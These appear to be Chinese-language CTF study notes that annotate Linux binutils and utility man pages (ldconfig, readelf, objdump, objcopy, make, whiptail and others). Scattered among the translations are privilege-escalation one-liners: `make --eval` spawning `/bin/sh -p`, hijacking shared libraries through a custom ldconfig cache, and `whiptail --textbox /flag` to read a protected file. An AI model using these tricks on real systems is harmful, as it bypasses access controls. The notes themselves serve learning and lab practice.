`ldconfig` 仅查看名为 `lib*.so*`（用于常规共享对象）或 `ld-*.so*`（用于动态加载器本身）的文件。其他文件将被忽略。此外，`ldconfig` 期望符号链接按某种模式设置，如下例所示，其中中间文件（此处为 `libfoo.so.1`）是库的 SONAME：

```
libfoo.so -> libfoo.so.1 -> libfoo.so.1.12
```

> 注意文件名格式

如果文件 `/etc/tunables.conf` 存在，则其中包含要应用于所有进程的可调项。这些可调项存储在缓存中，并在每个进程启动时应用。

```sh
# 普通权限构建缓存：将目录下 so 添加到链接缓存中，并输出到目录
/sbin/ldconfig -X -f /dev/null -C ~/myld.cache ~

# 查看缓存写入是否成功
/sbin/ldconfig -p -C ~/myld.cache | grep my
# 235 libs found in cache `/home/hacker/myld.cache'
#         lib.my.so (libc6,x86-64) => /home/hacker/lib.my.so
```
> 注意，共享库 so 的文件名使用 ldconfig 的格式。
> 提权时需覆盖已有 so 库

#### 选项

- `--format=fmt`, `-c fmt`  
    （自 glibc 2.2 起）使用缓存格式 `fmt`，其值为 `old`、`new` 或 `compat` 之一。自 glibc 2.32 起，默认值为 `new`。在此之前为 `compat`。

- `-C cache`  
    使用 `cache` 代替 `/etc/ld.so.cache`。

- `-f conf`  
    使用 `conf` 代替 `/etc/ld.so.conf`。

- `--print-cache`, `-p`  
    打印当前缓存中存储的目录列表和候选库列表。

- `-r root`  
    切换到并使用 `root` 作为根目录。

- `-t tunconf`  
    使用 `tunconf` 代替 `/etc/tunables.conf`。
    > 在新版 glibc 中添加

- `-X`  
    不更新链接。除非同时指定 `-N`，否则仍重建缓存。

#### 文件

- `/lib/ld.so`  
    是运行时链接器/加载器。

- `/etc/ld.so.conf`  
    参见 “ld.so.conf(5)”。

- `/etc/tunables.conf`  
    参见 “tunables.conf(5)”。

- `/etc/ld.so.cache`  
    包含在 `/etc/ld.so.conf` 指定目录以及受信任目录中找到的库的有序列表，以及 `/etc/tunables.conf` 中列出的任何可调项。


### strings - 打印文件中可打印字符序列

https://man7.org/linux/man-pages/man1/strings.1.html

## 概要

```sh
strings [-afovV] [-min-len]
        [-n min-len] [--bytes=min-len]
        [-t radix] [--radix=radix]
        [-e encoding] [--encoding=encoding]
        [-U method] [--unicode=method]
        [-] [--all] [--print-file-name]
        [-T bfdname] [--target=bfdname]
        [-w] [--include-all-whitespace]
        [-s] [--output-separator sep_string]
        [--help] [--version] file...
```

## 描述

对于给定的每个 `file`，GNU `strings` 打印至少 4 个字符长（或下方选项给定的长度）且后跟不可打印字符的可打印字符序列。

取决于 `strings` 程序的配置方式，它默认显示在每个文件中能找到的所有可打印序列，或者只显示位于可加载、已初始化数据段中的序列。如果文件类型无法识别，或者 `strings` 从标准输入读取，则它始终显示能找到的所有可打印序列。

`strings` 主要用于确定非文本文件的内容。

```sh
# 打印字符串及其十六进制偏移量
strings -t x /challenge/reverse-me 
```

参数：

- `-t radix`, `--radix=radix`  
    在每个字符串之前打印文件内的偏移量。单字符参数指定偏移量的进制——`o` 表示八进制，`x` 表示十六进制，`d` 表示十进制。

### readelf - 显示 ELF 文件的信息

https://man7.org/linux/man-pages/man1/readelf.1.html

```sh
readelf [OPTIONS] elffile...
```

`readelf` 显示一个或多个 ELF 格式目标文件的信息。选项控制要显示哪些特定信息。

`elffile`... 是要检查的目标文件。支持 32 位和 64 位 ELF 文件，也支持包含 ELF 文件的归档文件。

此程序执行与 `objdump` 类似的功能，但更详细，并且独立于 BFD 库存在，因此如果 BFD 中有错误，`readelf` 不会受影响。

示例：

```sh
# 查找符号名为 `d` 的表地址
readelf /challenge/substitution-sorcery -sW | grep ' d$'
  40: 0000000000002140   128 OBJECT  LOCAL  DEFAULT   18 d
```
- 128 字节对象，第18段

```sh
# 查看可执行文件的共享库依赖与搜索路径
readelf -d 路径
```

选项

- `-a`, `--all`  
    等价于指定 `--file-header`、`--program-headers`、`--sections`、`--symbols`、`--relocs`、`--dynamic`、`--notes`、`--got-contents`、`--version-info`、`--arch-specific`、`--unwind`、`--section-groups` 和 `--histogram`。
    
    注意——此选项本身不启用 `--use-dynamic`，因此如果命令行中没有该选项，则不会显示动态符号和动态重定位。

- `-d`, `--dynamic`  
    显示文件动态节的内容（如果有）。

- `--dyn-syms`  
    显示文件动态符号表节中的条目（如果有）。输出格式与 `--syms` 选项使用的格式相同。

- `-h`, `--file-header`  
    显示文件开头 ELF 头中包含的信息。

- `-l`, `--program-headers`, `--segments`  
    显示文件的段头中包含的信息（如果有）。
    
- `-S`, `--sections`, `--section-headers`  
    显示文件节头中包含的信息（如果有）。
	> `readelf -S /challenge/server | egrep '\.bss|\.data'`
    
- `-s`, `--symbols`, `--syms`  
    显示文件符号表节中的条目（如果有）。如果符号有关联的版本信息，也会显示。版本字符串显示为符号名的后缀，前面带有 `@` 字符。例如 `foo@VER_1`。如果该版本是解析未版本化符号引用时要使用的默认版本，则显示为后缀，前面带有两个 `@` 字符。例如 `foo@@VER_2`。

- `-x <number or name>`, `--hex-dump=<number or name>`  
    以十六进制字节显示指定节的内容。数字按节表中的索引标识特定节；任何其他字符串标识目标文件中具有该名称的所有节。此选项可以在命令行上重复多次，以请求多个十六进制转储。

- `-W`, `--wide`  
    不要为了使输出适合 80 列而断行。默认情况下，`readelf` 会为 64 位 ELF 文件断开节头和段列表行，以便它们适合 80 列。此选项使 `readelf` 将每个节头分别每个段打印在一行上，这在宽于 80 列的终端上可读性高得多。
    > 注意：若不添加此选项可能导致 grep 失败

### ldd - 打印共享对象依赖

https://man7.org/linux/man-pages/man1/ldd.1.html

```sh
ldd [option ...] file ...
```

`ldd` 打印命令行中每个程序或共享对象所需的共享对象（共享库）。其用法和输出示例如下：

```console
$ ldd /bin/ls;
    linux-vdso.so.1 (0x00007ffcc3563000)
    libselinux.so.1 => /lib64/libselinux.so.1 (0x00007f87e5459000)
    libcap.so.2 => /lib64/libcap.so.2 (0x00007f87e5254000)
    libc.so.6 => /lib64/libc.so.6 (0x00007f87e4e92000)
    ...
```

通常情况下，`ldd` 会调用标准动态链接器（参见 “ld.so(8)”），并将 `LD_TRACE_LOADED_OBJECTS` 环境变量设置为 `1`。这会使动态链接器检查程序的动态依赖项，并（根据 “ld.so(8)” 中描述的规则）查找和加载满足这些依赖项的对象。对于每个依赖项，`ldd` 显示匹配对象的位置以及其加载的（十六进制）地址。（`linux-vdso` 和 `ld-linux` 共享依赖项是特殊的；参见 “vdso(7)” 和 “ld.so(8)”）。

旧版 ldd 尝试直接执行以获取未知文件的依赖项，导致任意代码执行。

### nm - 列出目标文件中的符号

https://man7.org/linux/man-pages/man1/nm.1.html


```sh
nm [OPTIONS] [objfile]...
```

列出目标文件 `objfile`……中的符号。如果未将任何目标文件列为参数，`nm` 假定文件为 `a.out`。

对于每个符号，`nm` 显示：

- 符号值（地址），使用选项选择的进制，默认十六进制。
- 符号类型。如果为小写，符号通常是局部符号；如果为大写，符号是全局（外部）符号。不过，少数小写符号用于表示特殊的全局符号（`u`、`v` 和 `w`）。
    - `R`, `r`  
        符号位于只读数据段。

    - `T`, `t`  
        符号位于文本（代码）段。

- 符号名称。

选项

- `-a`, `--debug-syms`  
    显示所有符号，甚至仅调试器符号；通常不列出这些符号。
    
- `-D`, `--dynamic`  
    显示动态符号而不是普通符号。这仅对动态对象有意义，例如某些类型的共享库。

### objdump - 显示来自对象文件的信息

https://man7.org/linux/man-pages/man1/objdump.1.html

```sh
objdump [OPTIONS] objfile...
```

`objdump` 显示一个或多个目标文件的信息。选项控制要显示哪些特定信息。

`objfile`... 是要检查的目标文件。指定归档文件时，`objdump` 显示每个成员目标文件的信息。

```sh
# 反汇编，使用 intel 风格语法
objdump -d -M intel 目标文件

# 转储 `.rodata` 段的原始内容
objdump --full-contents --section=.rodata /challenge/reverse-me
```

指令：
- `-d, --disassemble[=symbol]`  
    显示输入文件中机器指令的汇编助记符。此选项仅反汇编预期包含指令的节。如果给出了可选的 `symbol` 参数（可能多次给出），则从（所有）`symbol` 开始显示汇编助记符。如果 `symbol` 是函数名，则反汇编将在函数末尾停止；否则将在遇到下一个符号时停止。如果没有任何 `symbol` 匹配，则不会显示任何内容。
    
- `-D, --disassemble-all`  
    类似 `-d`，但反汇编所有非空非 bss 节的内容，而不仅仅是预期包含指令的节。可以使用 `-j` 选择特定节。
    > 所有内容均反汇编为指令

- `-M options, --disassembler-options=options`  
    将目标特定信息传递给反汇编器。仅在某些目标上支持。如果需要指定多个反汇编器选项，则可以使用多个 `-M` 选项，或将它们放入逗号分隔的列表中。
	> 汇编风格（att, intel）

	- `-M intel`  
		使用 intel 语法格式

- `-R, --dynamic-reloc`  
    打印文件的动态重定位条目。这仅对动态对象有意义，例如某些类型的共享库。至于 `-r`，如果与 `-d` 或 `-D` 一起使用，则重定位会与反汇编交错打印。
    
    注意：`objdump` 不支持显示 RELR 类型重定位。这些可以由 `readelf` 程序显示。
	- `objdump -R /challenge/server | egrep ' read@| write@'`

- `-j name, --section=name`  
    显示节 `name` 的信息。此选项可以多次指定。

- `-s, --full-contents`  
    显示节的完整内容，通常与 `-j` 结合使用以请求特定节。默认情况下显示所有非空非 bss 节。默认情况下，任何压缩节都将以其压缩形式显示。为了查看解压缩形式的内容，请在命令行中添加 `-Z` 选项。

### objcopy - 复制和转换目标文件

https://sourceware.org/binutils/docs/binutils/objcopy.html

https://www.man7.org/linux/man-pages/man1/objcopy.1.html

```sh
objcopy [options] infile [outfile]
```

将一个目标文件的内容复制到另一个目标文件。注意，`objcopy` 应该能够在任意两种格式之间复制完全链接的文件。然而，在任意两种格式之间复制可重定位目标文件可能无法按预期工作。

```sh
# 从输入文件 elf_file 导出 .text 字段到 raw_file
objcopy --dump-section .text=raw_file elf_file

# 修改节 .rodata 的内容
objcopy --update-section .rodata=数据 文件
```
	
- `infile`、`outfile`  
    分别为输入文件和输出文件。如果未指定 `outfile`，`objcopy` 会创建一个临时文件，并直接重命名结果以使用 `infile` 的名称。

- `--add-section sectionname=filename`  
    在复制文件时添加名为 `sectionname` 的新节。新节的内容取自文件 `filename`。节的大小将是文件的大小。此选项仅适用于支持具有任意名称的节的文件格式。注意——可能需要使用 `--set-section-flags` 选项设置新创建节的属性。
    > 从参数值的 `filename` 文件中导入新节，`filename` -> `outfile`

- `--dump-section sectionname=filename`  
    将名为 `sectionname` 的节的内容放入文件 `filename`，覆盖之前可能存在的任何内容。此选项是 `--add-section` 的反操作。此选项类似于 `--only-section` 选项，不同之处在于它不创建格式化文件，只是将内容作为原始二进制数据转储，不应用任何重定位。此选项可以多次指定。
    > 导出节到参数值的 `filename` 文件中，`infile` -> `filename`

- `--update-section sectionname=filename`  
    用文件 `filename` 的内容替换名为 `sectionname` 的节的现有内容。节的大小将调整为文件大小。`sectionname` 的节标志将保持不变。对于 ELF 格式文件，节到段的映射也将保持不变，这是使用 `--remove-section` 后跟 `--add-section` 无法做到的。此选项可以多次指定。
    > 修改节

    注意——可以在同一命令行中同时使用 `--rename-section` 和 `--update-section` 来更新并重命名一个节。在这种情况下，将原始节名传递给 `--update-section`，将原始节名和新节名传递给 `--rename-section`。


## 未分类

### chsh - 更改登录 shell

https://www.man7.org/linux/man-pages/man1/chsh.1.html

```sh
chsh [-s shell] [-l] [-h] [-V] [username|UID]
```

#### 描述

`chsh` 用于更改登录 shell。如果未在命令行中指定 shell，`chsh` 会提示输入一个 shell。

如果链接了 libuser，`chsh` 支持非本地条目（kerberos、LDAP 等）；否则，对于非本地条目，请使用 `ypchsh(1)`、`lchsh(1)` 或任何其他实现。

#### 选项

- `-s`, `--shell shell`  
  指定登录 shell。

- `-l`, `--list-shells`  
  打印 `/etc/shells` 中列出的 shell 列表并退出。

- `-h`, `--help`  
  显示帮助文本并退出。（短选项 `-h` 自版本 2.30 起使用；较早版本使用现已弃用的 `-u`。）

- `-V`, `--version`  
  显示版本并退出。（短选项 `-V` 自版本 2.39 起使用；较早版本使用现已弃用的 `-v`。）

#### 有效 shell

`chsh` 将接受系统上任何可执行文件的完整路径名。

对于非特权用户，默认行为是仅接受 `/etc/shells` 文件中列出的 shell，并对 root 用户发出警告。也可以在编译时配置为对所有用户仅发出警告。

#### 退出状态

如果操作成功，返回 0；如果操作失败或命令语法无效，返回 1。

### make - 用于维护程序组的 GNU make 工具

```sh
make [OPTION]... [TARGET]...
```

`make` 实用程序将自动确定大型程序中哪些部分需要重新编译，并发出重新编译它们的命令。

```makefile
# makefile 格式
immediate : immediate ; deferred
        deferred
```

```sh
# 交互 shell，若文件已存在，需添加无条件 make 参数

# makefile 文件格式，全权限 shell
make --eval '不存在的目标文件 : ; /bin/sh -p'

# make 函数型，普通 shell
make --eval='$(shell /bin/sh 1>&0 2>&0)'
```

- `-B`、`--always-make`  
    无条件地 make 所有目标。

- `-E` `string`、`--eval` `string`  
    在解析任何 makefile 之前，使用 `eval` 函数解释 `string`。

- `-C` `dir`、`--directory=dir`  
    在读取 makefile 或执行任何其他操作之前，切换到目录 `dir`。如果指定了多个 `-C` 选项，每个都相对于前一个解释：`-C / -C etc` 等价于 `-C /etc`。这通常用于 `make` 的递归调用。


#### 函数调用

函数调用类似于变量引用。它可以出现在变量引用可以出现的任何位置，并使用与变量引用相同的规则展开。函数调用如下所示：

```makefile
$(function arguments)
```

或者如下所示：

```makefile
${function arguments}
```

##### `shell` 函数

`shell` 函数与除 `wildcard` 函数之外的任何其他函数都不同（参见“`wildcard` 函数”），因为它与 `make` 之外的世界通信。

`shell` 函数为 `make` 提供了与大多数 shell 中反引号（`` ` ``）相同的功能：它执行*命令展开*。这意味着它接受一个 shell 命令作为参数，并展开为该命令的输出。`make` 对结果所做的唯一处理是将每个换行符（或回车/换行对）转换为单个空格。如果有尾随（回车和）换行符，则直接移除。

`shell` 函数的替代方法是 `!=` 赋值运算符；它提供类似行为，但有细微差别（参见“设置变量”）。`!=` 赋值运算符包含在较新的 POSIX 标准中。

以下是 `shell` 函数的一些使用示例：

```makefile
contents := $(shell cat foo)
```

将 `contents` 设置为文件 `foo` 的内容，每行之间用空格（而不是换行符）分隔。


### `whiptail` - 从 shell 脚本显示对话框

```sh
whiptail [ --title title ] [ --backtitle backtitle ] [ --clear ] [ --default-item string ] [ --defaultno ] [ --fb ] [ --nocancel ] [ --yes-button text ] [ --no-button text ] [ --ok-button text ] [ --cancel-button text ] [ --noitem [ ] --output-fd fd ] [ --separate-output ] [ --scrolltext ] [ --topleft ] box-options
```

`whiptail` 是一个程序，允许你从 shell 脚本中使用对话框呈现各种问题或显示消息。目前实现了以下类型的对话框：

`yes/no` 框、`menu` 框、`input` 框、`message` 框、`text` 框、`info` 框、`checklist` 框、`radiolist` 框、`gauge` 框和 `password` 框。

```sh
# 读取文件，使用文本对话框
whiptail --textbox /flag 10 40
```

#### 框选项

##### `--textbox`

```
--textbox file height width
```

**text** 框允许你在对话框中显示文本文件的内容。它就像一个简单的文本文件查看器。用户可以使用大多数键盘上可用的 `UP/DOWN`、`PGUP/PGDN` 和 `HOME/END` 键在文件中移动。如果行太长而无法在框中显示，可以使用 `LEFT/RIGHT` 键水平滚动文本区域。为了方便，还提供了向前和向后搜索功能。